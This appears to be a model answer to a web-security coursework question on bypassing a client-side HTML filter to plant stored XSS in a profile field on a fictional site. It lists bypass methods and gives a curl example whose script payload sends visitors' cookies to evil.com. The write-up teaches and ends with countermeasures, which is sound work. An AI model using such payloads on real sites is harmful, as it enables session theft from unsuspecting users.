# Question C.1: Bypassing Client‑Side HTML Filtering (2 points)

**Goal:** Show how a malicious user *Eve* can still manage to embed HTML (and therefore JavaScript) in her *about‑me* field on **lessfriendly.com**, even though the client‑side script refuses to submit any text that contains obvious HTML markup.

---

## 1. Assumptions about the client‑side filter

| Assumption | Typical implementation |
|------------|------------------------|
| **Detection rule** | A simple regex such as `/[<>]/` or `/</?\w+/` that looks for the characters `<` or `>` (or the literal string `</` followed by a word). |
| **Action on detection** | Show an error dialog and abort the `fetch`/`XMLHttpRequest` that would send the data to the server. |
| **Location of validation** | Executed in the browser **before** the HTTP request is issued. |
| **Server‑side handling** | The server stores the received string verbatim and later renders it **without additional sanitisation** (as in the previous questions). |

Because the validation occurs only on the client, any request that **circumvents the JavaScript** can deliver the payload unchanged to the server.

---

## 2. General technique – *client‑side validation bypass*

1. **Craft a raw HTTP request** that contains the malicious HTML payload.
2. **Send the request directly** to the endpoint that processes the profile update (e.g., `POST /profile/about`).
3. The server receives the payload because it has no knowledge of the client‑side filter, and it stores it.
4. When another user views Eve’s profile, the stored HTML is rendered, recreating the XSS vector.

The crucial point is that **the server does not repeat the same validation**; it trusts the client. Therefore, any method that bypasses the browser‑side JavaScript is sufficient.

---

## 3. Concrete ways for Eve to bypass the filter

| Method | How it works | Why it defeats the filter |
|--------|--------------|---------------------------|
| **a. Manual HTTP request (cURL / HTTP client)** | `curl -X POST https://lessfriendly.com/api/profile/about -d "about=<script>…</script>" --cookie "session=…"` | The request is sent directly to the server; the JavaScript that would have displayed the error never runs. |
| **b. Browser developer tools / Network panel** | Open the *Update* request in the *Network* tab, edit the **Form Data** field to include `<script>…</script>`, and resend. | The same request is replayed, bypassing the original JavaScript validation. |
| **c. Intercepting proxy (e.g., Burp Suite, OWASP ZAP)** | Capture the outbound request, modify the body to contain HTML, and forward it. | The proxy works **after** the client‑side script, so the server sees the altered payload. |
| **d. Alternative endpoint (e.g., REST API)** | Discover that the site also exposes a JSON API (`POST /api/v1/users/me/about`). Send a JSON body `{"about": "<script>…</script>"}` using a script or Postman. | The API may not execute the same validation logic that the web UI uses. |
| **e. Encoding tricks that the naive filter misses** | Use HTML entity encoding (`&lt;script&gt;alert(1)&lt;/script&gt;`). If the server later **decodes** HTML entities before rendering, the script executes. | The filter only looks for raw `<`/`>` characters, not their escaped equivalents. |
| **f. Unicode homoglyphs / similar‑looking characters** | Replace `<` with the Unicode “FULLWIDTH LESS‑THAN SIGN” (U+FF1C) and `>` with “FULLWIDTH GREATER‑THAN SIGN” (U+FF1E). Some rendering pipelines normalise them to normal `<`/`>` before output. | The client‑side regex does not match the full‑width characters, yet the server may normalise them to real tags. |
| **g. Broken tag fragmentation** | Split the tag across lines or insert null bytes (`<scr\0ipt>`). Some browsers treat the null byte as a delimiter and still parse the tag; the filter may not recognise it. | Simple string matching fails on fragmented or null‑byte‑containing payloads. |

Any of the above methods allow Eve to store raw HTML in the *about‑me* field despite the client‑side check.

---

## 4. Step‑by‑step example using `curl`

```bash
# 1. Obtain a valid session cookie (e.g., by logging in via the browser).
SESSION=$(cat /tmp/session_cookie.txt)   # contains something like "session=abcd1234"

# 2. Define the malicious payload.
PAYLOAD='<script>fetch("https://evil.com/steal?u="+encodeURIComponent(document.cookie))</script>'

# 3. Send the request directly to the server, bypassing the UI validation.
curl -X POST "https://lessfriendly.com/api/profile/about" \
     -H "Cookie: $SESSION" \
     -H "Content-Type: application/x-www-form-urlencoded" \
     --data-urlencode "about=$PAYLOAD"
```
*The server receives the `about` parameter unchanged and stores it. When a logged‑in victim visits Eve’s profile, the script runs, achieving the same XSS effect as in the earlier questions.*

---

## 5. Why the bypass works in the given scenario
1. **Client‑side only** – The problem statement explicitly says the *client‑side* script checks for HTML; it does **not** mention any server‑side validation.
2. **Stateless HTTP** – The server treats each POST independently; it cannot know whether the request originated from the UI or from an external tool.
3. **No integrity protection** – There is no CSRF token or request signature that would tie the request to the original JavaScript code, so an attacker can replay a crafted request.

Therefore, the absence of server‑side sanitisation means that any method that reaches the server directly defeats the UI check.

---

## 6. Counter‑measures (for completeness)
* Perform **server‑side sanitisation** (e.g., OWASP Java HTML Sanitizer) regardless of client checks.
* Apply a strong **Content‑Security‑Policy** that disallows inline scripts.
* Use **nonce‑based** or **hash‑based** CSP for any allowed scripts, making injected scripts ineffective.
* Validate input on the server using a whitelist of allowed characters (e.g., only alphanumerics, punctuation) instead of a blacklist for `<`/`>`.
* Implement **integrity checks** (e.g., signed JWT payload) to ensure the request came from the legitimate UI.

---

### Conclusion
Even though the UI refuses to send text containing `<` or `>` characters, Eve can bypass this client‑side filter by sending a crafted HTTP request directly (via `curl`, a proxy, DevTools, or an alternative API). She can also exploit naive pattern matching by using entity encoding, Unicode homoglyphs, or fragmented tags that the filter does not recognise. Because the server lacks its own validation, the malicious HTML reaches storage and is rendered for other users, reinstating the XSS vulnerability.
